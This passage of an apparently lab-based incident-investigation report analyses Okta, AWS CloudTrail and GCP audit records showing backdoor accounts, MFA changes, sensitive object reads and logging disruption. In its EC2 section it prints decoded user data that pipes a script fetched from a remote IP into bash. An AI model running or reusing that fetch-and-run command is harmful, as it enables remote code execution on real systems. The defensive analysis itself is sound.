- **Reconciliation:** The seven C2 records match Q20's distribution. The Credential Access, Collection, Defense Evasion, and Impact totals align numerically with Q12, Q10, Q09, and Q11 respectively. The overall total of 29 is consistent with Q01 and Q03, although matching totals are not a row-level identity comparison.
- **Execution detail:** Six records were classified as Execution: three for `report.exe` and three for `powershell.exe`. These counts do not establish six unique launches, files, or successful actions.
- **Overall interpretation:** The distribution supports broad multi-stage suspicious activity spanning execution, persistence, credential access, defense evasion, collection, command and control, and impact-classified behavior.
- **Scope limitation:** This is a summary of CrowdStrike detection records associated with the username `mirage`, not a complete record of all endpoint activity. It did not filter or return hostname values.
- **Timeline limitation:** The summary contains no timestamps and cannot reconstruct event order.
- **Outcome limitation:** Detection counts and tactic classifications do not establish successful credential theft, persistence, document collection, security-control disablement, shadow-copy deletion, encryption, or exfiltration.
- **Filename limitation:** Filenames must be interpreted with their detection context and supporting command-line evidence. A filename alone does not establish maliciousness.
- **Exfiltration assessment:** Unchanged. This overview supplies no information about transmitted content, attacker receipt, or transfer completion.
- **Next step:** Run a scoped cross-source search for `mirage` to identify additional identity, cloud, email, endpoint, network, and alert evidence requiring investigation.
- **Screenshot:** `evidence/screenshots/P2-E07-endpoint-activity-overview.png`.

### P2-E08 — Cross-source evidence map for `mirage` (Q22)

- **Evidence source:** Scoped string search across `CommonSecurityLog`, `SecurityAlert`, `CrowdStrikeDetections`, `AWSCloudTrail`, `GCPAuditLogs`, `OktaV2_CL`, `SEG_MailGuard_CL`, and `MailGuard365_Threats_CL`.
- **Observed result:** Eight source-table summaries were returned.

| Source table              | Matching records |
| ------------------------- | ---------------: |
| `CommonSecurityLog`       |              149 |
| `SecurityAlert`           |               42 |
| `CrowdStrikeDetections`   |               29 |
| `AWSCloudTrail`           |               25 |
| `GCPAuditLogs`            |               13 |
| `OktaV2_CL`               |                6 |
| `SEG_MailGuard_CL`        |                4 |
| `MailGuard365_Threats_CL` |                3 |

- **Arithmetic total:** 271 record matches. This is not a count of unique events because sources may contain related or overlapping representations of activity.
- **Interpretation:** The string `mirage` appears in endpoint, network, alert, identity, cloud-audit, and email-security sources. Okta, AWS, and GCP therefore require investigation in addition to the endpoint and firewall evidence.
- **Scope distinction:** These sources are in scope for review; the platforms and associated accounts are not thereby confirmed compromised.
- **Okta comparison:** Q13 identified 36 available Okta records overall, whereas Q22 found six Okta records containing `mirage`. The six matches are a subset of the available identity telemetry.
- **CrowdStrike comparison:** The 29 endpoint matches are consistent with the earlier 29-record CrowdStrike totals.
- **Firewall comparison:** The 149 `CommonSecurityLog` matches equal Q15's count for `10.0.1.50`, but matching totals do not prove identical result sets or establish that `mirage` personally generated every firewall event.
- **Alert limitation:** The 42 `SecurityAlert` matches are not necessarily 42 incidents, unique attacks, or affected systems.
- **Email limitation:** The email-table counts do not establish seven unique or malicious emails; source overlap and clean or non-malicious records must be considered.
- **Identity and cloud unknowns:** MFA involvement, account-access method, API-token activity, cloud-resource use, and effects on other accounts remain unexamined.
- **Next steps:** Inspect the six Okta matches first, including event type, actor, geography, logon method, device operating system, and original target. Preserve AWS and GCP review as subsequent scope-validation work.
- **Screenshot:** `evidence/screenshots/P2-E08-mirage-source-map.png`.

### P2-E09 — Okta session, privilege, API-token, and MFA events (Q23)

- **Evidence source:** Six `OktaV2_CL` records containing `mirage`.
- **Common fields:** Every record identified `mirage@pkwork.onmicrosoft.com` as `ActorUsername` and Moscow, RU as the source geolocation.
- **Observed events:**

| Event                          | Source OS    | LogonMethod | Target                                          |
| ------------------------------ | ------------ | ----------- | ----------------------------------------------- |
| `user.session.start`           | macOS 14.2   | `PASSWORD`  | Salesforce (`AppUser`)                          |
| `user.account.privilege.grant` | macOS 14.2   | Blank       | Mirage (`mirage@pkwork.onmicrosoft.com`)        |
| `system.api_token.create`      | Ubuntu 22.04 | Blank       | `Backdoor API Token`                            |
| `user.mfa.factor.deactivate`   | Ubuntu 22.04 | Blank       | Priya Sharma (`psharma@pkwork.onmicrosoft.com`) |
| `user.mfa.factor.reset_all`    | Ubuntu 22.04 | Blank       | CEO PKWork (`ceo@pkwork.onmicrosoft.com`)       |
| `user.mfa.factor.update`       | Ubuntu 22.04 | Blank       | Mirage (`mirage@pkwork.onmicrosoft.com`)        |

- **Session finding:** Okta recorded a session-start event attributed to `mirage`, using `PASSWORD` as the logon method and targeting a Salesforce application object. Salesforce data access or actions were not established.
- **MFA homework finding:** The returned session record does not confirm an MFA challenge or successful second-factor validation. The separate MFA events demonstrate administrative MFA activity, not MFA use during that session. MFA bypass, absence, requirement, and successful validation remain unconfirmed.
- **Privilege finding:** Okta recorded a privilege grant with `mirage` as actor and target. This supports an apparent self-involving privilege grant, but the exact role, its subsequent use, and its persistence are unknown.
- **API-token finding:** Okta recorded creation of `Backdoor API Token`. Its likely purpose was programmatic or persistent API access, reducing reliance on repeated interactive logins. Token permissions, use, accessed resources, current status, and revocation remain unknown.
- **Other-account finding:** `psharma@pkwork.onmicrosoft.com` was targeted by an MFA-factor deactivation event, and `ceo@pkwork.onmicrosoft.com` was targeted by an MFA reset-all event. Both accounts are now directly in scope for identity-security review.
- **Scope limitation:** These events do not independently prove subsequent login to or takeover of the Priya Sharma or CEO accounts. Deactivation of one factor does not establish that every MFA factor was disabled, and `user.mfa.factor.update` does not reveal the exact change to Mirage's factor.
- **Account-access assessment:** The combined session, privilege, token, and MFA activity strongly supports likely compromise or abuse of the `mirage` identity. It does not identify the operator, establish how the password was obtained, or prove a causal connection to the earlier LSASS detections.
- **Geolocation limitation:** Moscow/RU is a source-geolocation attribute, not proof of physical location or attribution.
- **Device limitation:** The macOS and Ubuntu values may represent different clients or telemetry contexts. They do not establish the number of devices or attackers.
- **Chronology limitation:** Q23 did not return timestamps. Portal row order must not be used as the event sequence.
- **Response implications for later reporting:** Review the privilege grant and all three accounts' MFA configurations; investigate the named API token's scope and use; review Salesforce activity; and consider controlled session, credential, token, privilege, and MFA remediation. These are recommendations only—no containment or configuration changes have been performed.
- **Next step:** Retrieve reliable timestamps for the six Okta events and construct an identity-event chronology without relying on row order.
- **Screenshot:** `evidence/screenshots/P2-E09-okta-identity-events.png`.

### P2-E10 — Okta timestamp review (Q24)

- **Evidence source:** The six `OktaV2_CL` records containing `mirage`, projected with `TimeGenerated` and sorted ascending.
- **Observed result:** All six records had the same displayed `TimeGenerated`: Dec 5, 2026 7:15:52 PM. The event, actor, logon-method, device, and target values were otherwise consistent with Q23.
- **Chronology finding:** Sorting did not establish an order among the six events because all timestamp values were tied. The returned row order must not be interpreted as the attacker-action sequence.
- **Sequence limitations:** The evidence does not establish that the session started first, that the privilege grant preceded or enabled token creation, or that token creation and MFA changes occurred in the displayed order.
- **Timestamp-cause limitation:** The identical values could reflect timestamp precision, ingestion behavior, lab-data construction, or another cause. No cause has been established, and simultaneous real-world execution must not be assumed.
- **Firewall comparison:** Q18's `CommonSecurityLog` alert displayed Dec 5, 2026 7:17:50 PM, which is 1 minute 58 seconds after the shared Okta display timestamp. This is a displayed-time comparison only; it does not establish causation or equivalent source-event timing across the two tables.
- **Cross-stage limitation:** These December 5 `TimeGenerated` values must not be merged uncritically with Part 1's June 2 CrowdStrike `FirstBehavior` values.
- **Portal timezone:** Unconfirmed.
- **Identity assessment:** Unchanged. The session, privilege grant, API-token creation, and MFA-related events remain significant identity evidence. Priya Sharma and CEO PKWork remain in scope as targets of MFA-related events, without proof of subsequent account access or takeover.
- **Next step:** Review AWS and GCP audit activity separately to determine what actions, actors, resources, and timestamps those sources contain.
- **Screenshot:** `evidence/screenshots/P2-E10-okta-timestamps.png`.

### P2-E11 — AWS CloudTrail activity attributed to `mirage` (Q26)

- **Evidence source:** 25 `AWSCloudTrail` records containing `mirage`.
- **Common observed fields:** Every record displayed `TimeGenerated = Dec 5, 2026 7:17:32 PM`, `UserIdentityType = IAMUser`, `UserIdentityUserName = mirage`, `UserIdentityAccessKeyId = AKIAIOSFODNN7EXAMPLE`, `SessionMfaAuthenticated = false`, `SourceIpAddress = 198.51.100.42`, and `AWSRegion = us-east-1`.
- **Blank fields:** No `ErrorCode` or `Resources` values were displayed in the supplied results. Blank error fields do not independently prove success, and blank resource fields do not prove that no resources were involved.
- **Observed operations by analytical area:**

| Area                         | Operations                                                                                                                                                                | Records |
| ---------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------: |
| Session and identity context | `ConsoleLogin`, `GetCallerIdentity`                                                                                                                                       |       2 |
| Discovery-oriented reads     | `ListUsers`, `ListGroups`, `ListRoles`, `GetUser`, `ListAccessKeys`, `DescribeVpcs`, `DescribeSubnets`, `DescribeSecurityGroups`, `DescribeNetworkInterfaces`, `ListKeys` |      10 |
| IAM changes                  | `CreateUser`, `CreateAccessKey`, `AttachUserPolicy`, `CreateLoginProfile`                                                                                                 |       4 |
| Compute/network changes      | `AuthorizeSecurityGroupIngress`, `RunInstances`, `ModifyInstanceAttribute`, `DisassociateIamInstanceProfile`                                                              |       4 |
| S3 object access             | Three `GetObject` records                                                                                                                                                 |       3 |
| Audit-logging changes        | `StopLogging`, `DeleteTrail`                                                                                                                                              |       2 |

- **Assessment:** In the incident context, the records strongly support investigation of likely abuse of the AWS IAM identity or credentials associated with `mirage`. They raise concerns about discovery, credential or persistence creation, privilege modification, compute/network changes, S3 data access, and audit-logging disruption.
- **Outcome limitation:** The selected fields do not prove that any requested change, object retrieval, instance launch, logging change, or other operation completed successfully.
- **AWS scope:** The AWS IAM identity `mirage` and the recorded operations are in scope. Compromise of the entire AWS account or organization is not established.
- **Open AWS questions:** Identify the target user and policy for IAM changes, any newly created user/key/login profile, affected security groups and instances, S3 buckets and objects, CloudTrail trails, and the outcomes of all security-sensitive operations.
- **MFA limitation:** `SessionMfaAuthenticated = false` is an observed AWS session attribute. It does not prove MFA bypass, disablement, or absence and does not answer the separate Okta-login MFA question.
- **Access-key limitation:** `AKIAIOSFODNN7EXAMPLE` is a documentation-style example identifier and is treated as a likely lab placeholder, not a reliable unique real-world credential fingerprint. No secret key was returned.
- **Source-IP correlation:** `198.51.100.42` also appeared as a suspicious email sender IP and an allowed Q16 destination. This recurrence is a correlation point, not proof of common ownership, device, operator, or real-world attribution.
- **Chronology limitation:** All 25 AWS records share the same timestamp. Their displayed order is not an attack sequence, and no causal ordering can be inferred.
- **Cross-table timing:** The displayed AWS time is 1 minute 40 seconds after the shared Okta timestamp and 18 seconds before the firewall-alert timestamp. This does not establish causation or equivalent source-event timing.
- **Data-access assessment:** The three S3 `GetObject` records create a potential cloud data-access concern, but object identities, retrieval success, content, and subsequent exfiltration remain unknown.
- **Next step:** Inspect request, response, and additional-event details for the security-sensitive AWS operations to identify targets, resources, and available outcome evidence.
- **Screenshot:** `evidence/screenshots/P2-E11-aws-cloudtrail-events-1.png` & `evidence/screenshots/P2-E11-aws-cloudtrail-events-2.png` (or the numbered multi-screenshot variants).

### P2-E12 — AWS IAM identity creation and CloudTrail targeting details (Q27)

- **Evidence source:** Six security-sensitive records from the 25 AWS CloudTrail matches reviewed in Q26.
- **Common displayed timestamp:** Dec 5, 2026 7:17:32 PM. All timestamps are tied, so event order and causation cannot be inferred from display order or event-ID numbering.
- **CreateUser:** Request targeted `backdoor-svc`. Response metadata returned user ID `AIDAJEXAMPLEBACKDOOR` and ARN `arn:aws:iam::123456789012:user/backdoor-svc`. This strongly supports recorded creation of the AWS IAM identity.
- **CreateAccessKey:** Request targeted `backdoor-svc`. Response metadata returned access-key ID `AKIAI99ATTACKKEY` with status `Active`. This supports an active access-key response at the time recorded; current status and subsequent use remain unknown. No secret access key was returned.
- **CreateLoginProfile:** Request targeted `backdoor-svc` with `passwordResetRequired = false`. Response metadata returned a login profile for that user. This supports recorded console-profile creation, not subsequent console login.
- **AttachUserPolicy:** Request targeted `backdoor-svc` with `arn:aws:iam::aws:policy/AdministratorAccess`. No response details were displayed. The privileged policy-attachment request is confirmed as telemetry, but successful attachment is not established.
- **StopLogging:** Request targeted `management-events-trail`. No response details were displayed. Actual cessation of logging remains unconfirmed.
- **DeleteTrail:** Request targeted the same `management-events-trail`. No response details were displayed. Actual trail deletion remains unconfirmed.
- **Outcome limitation:** Blank error fields were not used as proof of success. Creation findings rely on returned response metadata; the policy and CloudTrail changes remain outcome-unconfirmed.
- **Persistence assessment:** The created IAM user, access-key response, and login-profile response are strongly consistent with an effort to establish programmatic and console persistence in AWS. Credential use and continued existence are unknown.
- **Privilege assessment:** Successful attachment of AdministratorAccess would grant broad privileges, but that outcome is not confirmed.
- **Defense-evasion assessment:** StopLogging and DeleteTrail requests targeting the same trail support concern about audit-log disruption. They do not prove logging loss or evidence destruction.
- **Scope expansion:** AWS IAM user `backdoor-svc`, access-key ID `AKIAI99ATTACKKEY`, policy `AdministratorAccess`, and trail `management-events-trail` are now directly in scope for review.
- **Credential distinction:** The AWS access key is separate from Okta's `Backdoor API Token`; they must not be treated as one credential or artifact.
- **Data-access limitation:** These findings do not establish whether S3 objects were retrieved or whether endpoint data was exfiltrated.
- **Response considerations for later reporting:** Preserve available evidence, then recommend authoritative review of the backdoor identity, access key, login profile, policy attachment, and trail status, followed by appropriately controlled remediation. No AWS changes have been performed during this investigation.
- **Next step:** Inspect the three S3 `GetObject` records to identify requested buckets/objects and available response or error information.
- **Screenshot:** `evidence/screenshots/P2-E12-aws-iam-cloudtrail-details.png`.

### P2-E13 — S3 object-read requests targeting `corp-data-prod` (Q28)

- **Evidence source:** Three `AWSCloudTrail` `GetObject` records from the previously identified `mirage` matches.
- **Common observed fields:** All three records displayed Dec 5, 2026 7:17:32 PM, IAM user `mirage`, and access-key ID `AKIAIOSFODNN7EXAMPLE`.
- **Requested objects:**

| AwsEventId                             | Bucket           | Object key                         |
| -------------------------------------- | ---------------- | ---------------------------------- |
| `a1b2c3d4-0013-4000-8000-000000000013` | `corp-data-prod` | `finance/2026-budget-final.xlsx`   |
| `a1b2c3d4-0014-4000-8000-000000000014` | `corp-data-prod` | `hr/employee-records-full.csv`     |
| `a1b2c3d4-0015-4000-8000-000000000015` | `corp-data-prod` | `secrets/api-keys-production.json` |

- **Observed meaning:** CloudTrail recorded three S3 object-read API requests targeting three distinct keys in one bucket, attributed to IAM user `mirage`.
- **Potential sensitivity:** The object names suggest financial information, employee/HR records, and production API secrets. Their actual contents and sensitivity have not been validated.
- **Outcome limitation:** No response, additional-event, resource, or error values were displayed. Object existence, authorization, request success, complete retrieval, and viewing of content remain unconfirmed. Blank error fields were not treated as proof of success.
- **Exfiltration limitation:** These records do not prove transfer outside AWS or establish that the objects were sent to `192.0.2.100`. They remain separate from the endpoint/network exfiltration concern.
- **Homework assessment:** What was exfiltrated remains unknown. The three S3 objects may be documented only as targets of read requests, not confirmed exfiltrated files.
- **Credential-risk limitation:** The name `secrets/api-keys-production.json` raises a serious potential credential-exposure concern, but the object's content, validity of any credentials, and successful retrieval are unknown.
- **Chronology limitation:** All three timestamps are tied. `AwsEventId` distinguishes records but does not establish their operational order.
- **Scope expansion:** Bucket `corp-data-prod`, its three requested keys, associated IAM permissions, access controls, and available object-access evidence are now in scope.
- **Response considerations for later reporting:** Preserve evidence; coordinate with cloud and data owners; validate request outcomes and object sensitivity through authorized processes; and assess access/credential remediation without exposing object contents. No cloud resources or data were accessed or changed during this investigation.
- **Next step:** Inspect request and response details for the four EC2 compute/network-change records to identify affected resources and available outcome evidence.
- **Screenshot:** `evidence/screenshots/P2-E13-aws-s3-object-requests.png`.

### P2-E14 — AWS EC2 exposure, instance launch, and encoded user data (Q29)

- **Evidence source:** Four EC2 compute/network-change records from the previously identified AWS `mirage` matches.
- **Common displayed timestamp:** Dec 5, 2026 7:17:32 PM. All timestamps are tied, so display order and event-ID numbering do not establish chronology.
- **AuthorizeSecurityGroupIngress:** Request targeted security group `sg-0a1b2c3d4e5f67890` with `ipProtocol = -1` and `cidrIp = 0.0.0.0/0`, representing all protocols/ports from all IPv4 source addresses. Response contained `requestId = abcd-1234` and `return = true`, supporting successful processing of the ingress-authorization request.
- **Ingress limitations:** The record does not establish actual internet reachability, attached resources, supporting routing/network controls, or current rule state. It concerns inbound access and does not establish exfiltration.
- **RunInstances:** Request specified instance type `p3.16xlarge`, image `ami-0abcdef1234567890`, and minimum/maximum counts of five. Response returned instance IDs `i-0a1b2c3d4e5f00001` through `i-0a1b2c3d4e5f00005`. This supports a processed launch response containing five instances.
- **Compute-risk assessment:** Five large GPU-accelerated instances raise concern about costly compute-resource abuse. Cryptomining is only a hypothesis; workload, running state, costs, current state, and security-group attachment remain unknown.
- **ModifyInstanceAttribute:** Request targeted `i-0a1b2c3d4e5f00001`, which was also present in the RunInstances response. This establishes resource linkage but not operational order.
- **Encoded user data:** The Base64 value statically decoded to the following evidence text; it was not executed and its URL was not visited:

  ```bash
  #!/bin/bash
  curl https://185.220.101.55/shell.sh | bash
  ```

```

 User-data interpretation: If executed, the script would retrieve remote content and pass it to Bash. This is consistent with attempted remote-code staging/execution in the incident context.
 User-data limitations: No response confirming the attribute modification was displayed. Modification success, user-data execution, download success, remote-script content, execution outcome, and subsequent network activity remain unknown. The URL/IP is an investigative indicator, not attribution.
 DisassociateIamInstanceProfile: Request targeted association iip-assoc-0a1b2c3d4e5f67890. No response details were displayed. Successful disassociation, affected instance, and affected IAM profile remain unknown. The operation does not inherently delete the role or profile.
 Scope expansion: The security group, five returned instance IDs, launch image/type, user-data URL, modified instance, and IAM-instance-profile association are now in scope for authorized cloud review.
 Exfiltration assessment: Unchanged. These infrastructure records do not establish the content or outcome of the S3 reads or endpoint-to-C2 traffic.
 Response considerations for later reporting: Preserve evidence and recommend authorized validation of the security-group rule, five instances and their workloads, modified user data, and instance-profile association. Any shutdown, rule removal, credential action, or other remediation requires the incident-response process; no cloud changes were performed here.
 Next step: Inspect ConsoleLogin and GetCallerIdentity details for AWS authentication/session context and available outcome information.
 Screenshot: evidence/screenshots/P2-E14-aws-ec2-infrastructure-events.png.

```

### P2-E15 — AWS console-login outcome and caller identity (Q30)

- **Evidence source:** `ConsoleLogin` and `GetCallerIdentity` records from the previously identified AWS `mirage` matches.
- **Common displayed timestamp:** Dec 5, 2026 7:17:32 PM. Both records are tied with the other AWS events, so their order and causal relationship cannot be inferred.
- **Common identity/source fields:** Both records identified IAM user `mirage`, ARN `arn:aws:iam::123456789012:user/mirage`, account `123456789012`, access-key ID `AKIAIOSFODNN7EXAMPLE`, `SessionMfaAuthenticated = false`, source IP `198.51.100.42`, and a Windows NT 10.0-containing user agent.
- **ConsoleLogin finding:** `ResponseElements` contained `{"ConsoleLogin":"Success"}`, supporting successful AWS Management Console authentication attributed to IAM user `mirage`.
- **AWS MFA finding:** `AdditionalEventData` contained `MFAUsed = No`, and `SessionMfaAuthenticated` was `false`. No MFA was recorded as used for this successful AWS console login. This does not establish whether MFA was configured, required, disabled, or bypassed.
- **Okta distinction:** This AWS MFA result does not answer the separate Okta-login MFA question. The Okta session remains recorded as `PASSWORD`, with MFA challenge/validation unknown.
- **Console additional data:** `MobileVersion = No` and `LoginTo = https://console.aws.amazon.com` were recorded. `MobileVersion` does not independently establish the operator's physical device.
- **GetCallerIdentity finding:** Response metadata returned principal ARN `arn:aws:iam::123456789012:user/mirage`, user ID `AIDAJEXAMPLE1ROGUE`, and account `123456789012`. This supports that the credentials used for the STS call resolved to the `mirage` IAM principal.
- **Human-attribution limitation:** Neither record identifies the human operator or establishes how credentials were obtained. Use of compromised credentials would still be logged under the associated IAM principal.
- **Authentication-mechanism limitation:** The common placeholder access-key ID must not be used to claim that console authentication itself used an access key or that every AWS operation used the same mechanism.
- **Device limitation:** The user agent does not prove the source was `win11a`, Windows 11, or a particular physical device; user-agent information can be incomplete or spoofed.
- **Account distinction:** The successful console login concerned `mirage`, not the newly created `backdoor-svc` user.
- **Overall assessment:** Successful console access without recorded MFA, combined with security-sensitive AWS operations and backdoor-credential creation metadata, strongly supports compromise or abuse of AWS access associated with `mirage`.
- **Unresolved chronology:** Console login cannot be placed before `GetCallerIdentity` or any other AWS operation because all displayed timestamps are tied.
- **Unresolved outcomes:** These two records do not establish the success of all other AWS changes or subsequent use of `backdoor-svc` credentials.
- **Next step:** Inspect the GCP audit-log schema, then examine the 13 GCP records containing `mirage` for actors, operations, resources, and outcomes.
- **Screenshot:** `evidence/screenshots/P2-E15-aws-console-caller-identity.png`.

### P2-E16 — GCP audit overview for project `pocaas-prod-01` (Q32)

- **Evidence source:** 13 `GCPAuditLogs` records containing `mirage`.
- **Common observed fields:** All records displayed `TimeGenerated = Dec 5, 2026 7:19:18 PM`, top-level `PrincipalEmail = mirage@pkwork.onmicrosoft.com`, `ProjectId = pocaas-prod-01`, `Status = {}`, `Severity = INFO`, caller IP `198.51.100.42`, and a caller-supplied user agent containing Windows NT 10.0.
- **Severity limitation:** `INFO` does not mean benign. Administrative and data-access activity can remain security-relevant at informational severity.
- **Observed operations using GCP `Timestamp`:**

| Displayed Timestamp — Oct 2, 2026 | InsertId          | Operation                          | Resource/target              |
| --------------------------------- | ----------------- | ---------------------------------- | ---------------------------- |
| 2:00:05 PM                        | `gcp-insert-0001` | `CreateServiceAccount`             | `projects/pocaas-prod-01`    |
| 2:01:20 PM                        | `gcp-insert-0002` | `CreateServiceAccountKey`          | `projects/pocaas-prod-01`    |
| 2:02:45 PM                        | `gcp-insert-0003` | `SetIamPolicy`                     | `projects/pocaas-prod-01`    |
| 2:03:30 PM                        | `gcp-insert-0004` | `compute.firewalls.insert`         | `allow-all-ingress`          |
| 2:04:15 PM                        | `gcp-insert-0005` | `compute.instances.insert`         | `crypto-miner-01`            |
| 2:04:45 PM                        | `gcp-insert-0006` | `compute.instances.insert`         | `crypto-miner-02`            |
| 2:05:30 PM                        | `gcp-insert-0007` | `storage.objects.list`             | `pocaas-confidential-data`   |
| 2:06:10 PM                        | `gcp-insert-0008` | `storage.objects.get`              | `financial-report-2026.xlsx` |
| 2:06:35 PM                        | `gcp-insert-0009` | `storage.objects.get`              | `employee-pii-export.csv`    |
| 2:07:50 PM                        | `gcp-insert-0010` | `DeleteSink`                       | `export-all-logs`            |
| 2:08:30 PM                        | `gcp-insert-0011` | `UpdateSink`                       | `projects/pocaas-prod-01`    |
| 2:11:45 PM                        | `gcp-insert-0024` | `storage.objects.get`              | `api-keys-production.json`   |
| 2:12:00 PM                        | `gcp-insert-0025` | `google.iam.admin.v1.SetIamPolicy` | `projects/pocaas-prod-01`    |

- **Identity discrepancy:** In `gcp-insert-0001`, nested `AuthenticationInfo.principalEmail` was `rogue-actor@pocaas-prod-01.iam.gserviceaccount.com`, while nested `principalSubject` and top-level `PrincipalEmail` referenced `mirage@pkwork.onmicrosoft.com`. The caller, target, and meaning of these fields require request/response and authorization validation.
- **Security concerns:** The records raise concerns about service-account persistence, IAM-policy modification, firewall exposure, compute abuse, storage discovery/access, and logging-export disruption.
- **Outcome limitation:** The selected fields do not prove that service accounts, keys, firewall rules, instances, IAM changes, or logging-sink changes were successfully created or applied.
- **Resource-name limitations:** `allow-all-ingress` does not reveal the actual firewall configuration; `crypto-miner-01/02` do not prove cryptomining; and `DeleteSink` does not establish that all logging stopped.
- **Storage finding:** Object-read events targeted `financial-report-2026.xlsx`, `employee-pii-export.csv`, and `api-keys-production.json` in bucket `pocaas-confidential-data`. Their names suggest potential sensitivity, but read success, content, retrieval completeness, and subsequent disclosure remain unknown.
- **Exfiltration assessment:** Unchanged. These are targets of GCP object-read events, not confirmed exfiltrated files. No linkage to the endpoint-to-C2 traffic or AWS S3 objects has been established.
- **Timestamp limitation:** `Timestamp` varies on Oct 2, 2026 and spans 11 minutes 55 seconds, while `TimeGenerated` is tied on Dec 5, 2026. `Timestamp` supports only a provisional GCP-only ordering at this stage. The fields must remain separate, and no cross-cloud chronology is inferred.
- **Completeness limitation:** The query searched only for `mirage`. Insert IDs skip from 0011 to 0024, justifying a later project/time-window review but not proving twelve intervening malicious events.
- **Source-context limitation:** The repeated caller IP is a correlation point, not attribution. The caller-supplied user agent does not prove use of `win11a` or a particular physical Windows device.
- **Scope expansion:** Project `pocaas-prod-01`, referenced service-account identities, IAM changes, firewall and instance resources, bucket/objects, and logging sinks are now in scope for authorized review.
- **Next step:** Inspect request, response, authorization, and status details for the service-account, key-creation, and two IAM-policy events, redacting any private key material or credentials.
- **Screenshot:** `evidence/screenshots/P2-E16-gcp-audit-overview.png`.

### P2-E17 — GCP service-account creation and IAM-policy details (Q33)

- **Coverage limitation:** Q33 returned three records, not four. Its `has "CreateServiceAccount"` filter omitted the separate `CreateServiceAccountKey` method because `has` is term-based rather than a general substring test. The key-creation event remains unexamined.
- **CreateServiceAccount (`gcp-insert-0001`):** The request specified account ID `backdoor-svc-gcp` and display name `Backdoor Service Account` in project `pocaas-prod-01`. Authorization information recorded `iam.serviceAccounts.create` as granted on the project.
- **Creation response:** Response metadata identified service account `backdoor-svc-gcp@pocaas-prod-01.iam.gserviceaccount.com` with unique ID `110000000000000001`. This strongly supports that GCP returned service-account creation details for that identity.
- **Identity discrepancy:** The created identity was `backdoor-svc-gcp`, not `rogue-actor`. However, top-level `PrincipalEmail` referenced `mirage@pkwork.onmicrosoft.com`, nested `AuthenticationInfo.principalEmail` referenced `rogue-actor@pocaas-prod-01.iam.gserviceaccount.com`, and nested `principalSubject` referenced `user:mirage@pkwork.onmicrosoft.com`. The definitive caller interpretation remains unresolved.
- **Project SetIamPolicy (`gcp-insert-0003`):** Authorization information recorded `resourcemanager.projects.setIamPolicy` as granted on `projects/pocaas-prod-01`.
- **Owner binding:** Request and response policy data contained role `roles/owner` for member `serviceAccount:backdoor-svc-gcp@pocaas-prod-01.iam.gserviceaccount.com`. The returned policy strongly supports a project Owner binding for the backdoor service account.
- **Owner-binding limitations:** Current configuration, subsequent service-account use, accessed resources, and effects on other project-policy bindings remain unknown. The evidence does not establish that this was the project's only binding or that other bindings were removed.
- **Service-account SetIamPolicy (`gcp-insert-0025`):** The request targeted `deploy-pipeline@pocaas-prod-01.iam.gserviceaccount.com` and specified role `roles/iam.serviceAccountTokenCreator` for `user:mirage@pkwork.onmicrosoft.com`.
- **TokenCreator authorization and outcome:** Authorization information recorded `iam.serviceAccounts.setIamPolicy` as granted on the referenced service account. The response was `{}`, so successful application of the policy change is not established.
- **TokenCreator interpretation:** If applied, the requested role could allow `mirage` to create tokens for and act as `deploy-pipeline` within that service account's privileges. Actual token creation, impersonation, and subsequent use remain unconfirmed.
- **Event distinction:** The project Owner binding and the service-account TokenCreator request are separate operations with different resources, roles, members, and outcome evidence; they are not duplicates.
- **Overall assessment:** The service-account creation response and returned Owner binding strongly support GCP persistence and privilege-escalation activity. The TokenCreator request represents another potential access path, but its outcome is unknown.
- **Authorization-field limitation:** `granted = true` records an authorization decision and was not used alone as proof of resource creation or policy application.
- **Exfiltration assessment:** Unchanged. These IAM findings do not establish object-read success, transmitted content, or completed exfiltration.
- **Response considerations for later reporting:** Preserve evidence and recommend authorized review of both service accounts, the project Owner binding, the service-account policy, keys/tokens, and subsequent use. No IAM changes were performed during this investigation.
- **Next step:** Query the omitted `CreateServiceAccountKey` event using an exact method-name match and redact any private key material.
- **Screenshot:** `evidence/screenshots/P2-E17-gcp-service-account-iam-details.png`.

### P2-E18 — GCP service-account key metadata for `backdoor-svc-gcp` (Q34)

- **Query correction:** Q34 used the exact method name `google.iam.admin.v1.CreateServiceAccountKey` and returned the one record omitted by Q33.
- **Record identity:** `gcp-insert-0002`.
- **Displayed timestamps:** GCP `Timestamp = Oct 2, 2026 2:01:20 PM`; `TimeGenerated = Dec 5, 2026 7:19:18 PM`. These fields remain separate and support no new cross-cloud chronology.
- **Principal and authorization:** Top-level `PrincipalEmail` and nested `AuthenticationInfo.principalEmail` were both `mirage@pkwork.onmicrosoft.com`. Authorization information recorded `iam.serviceAccountKeys.create` as granted on `backdoor-svc-gcp@pocaas-prod-01.iam.gserviceaccount.com`.
- **Request:** Targeted the `backdoor-svc-gcp` service account and specified `KEY_ALG_RSA_2048`.
- **Response:** Returned `ServiceAccountKey` metadata with resource name `projects/pocaas-prod-01/serviceAccounts/backdoor-svc-gcp@pocaas-prod-01.iam.gserviceaccount.com/keys/abc123def456`.
- **Credential handling:** No private key material appeared in the returned output. Key ID `abc123def456` and its resource name are metadata, not the private credential itself.
- **Assessment:** The returned key metadata supports creation of a service-account-key object associated with the previously identified backdoor service account. Together with the service-account creation response and returned project Owner binding, this strongly supports a GCP persistence and privilege-escalation chain.
- **Provisional GCP sequence:** The GCP `Timestamp` field places service-account creation at 2:00:05 PM, key creation at 2:01:20 PM, and project IAM-policy change at 2:02:45 PM. This remains a GCP-only chronology using that field.
- **Outcome limitations:** Private-key delivery, download, retention, validity, subsequent use, accessed resources, and current key existence remain unknown.
- **Authorization limitation:** `granted = true` was not used alone as proof of key creation; the assessment relies on the returned key metadata.
- **Exfiltration assessment:** Unchanged. This credential-creation finding does not establish successful object reads, transfer outside GCP, or the content of endpoint-to-C2 traffic.
- **Response considerations for later reporting:** Preserve evidence and recommend authorized review of key `abc123def456`, its service account, associated Owner privileges, and any subsequent use. No keys or IAM configurations were changed during this investigation.
- **Next step:** Inspect the GCP firewall insertion and two compute-instance insertion records to determine requested configurations and available response evidence.
- **Screenshot:** `evidence/screenshots/P2-E18-gcp-service-account-key.png`.

### P2-E19 — GCP unrestricted-ingress request and GPU-instance creation responses (Q35)

- **Evidence source:** Three Compute Engine records from the previously identified GCP `mirage` matches.
- **Firewall request (`gcp-insert-0004`):** Requested firewall `allow-all-ingress` with direction `INGRESS`, allowed protocol `all`, source range `0.0.0.0/0`, and priority 100. Authorization information recorded `compute.firewalls.create` as granted.
- **Firewall response:** Response contained a `targetLink` referencing the `allow-all-ingress` firewall resource. This supports a processed insert operation with returned resource metadata.
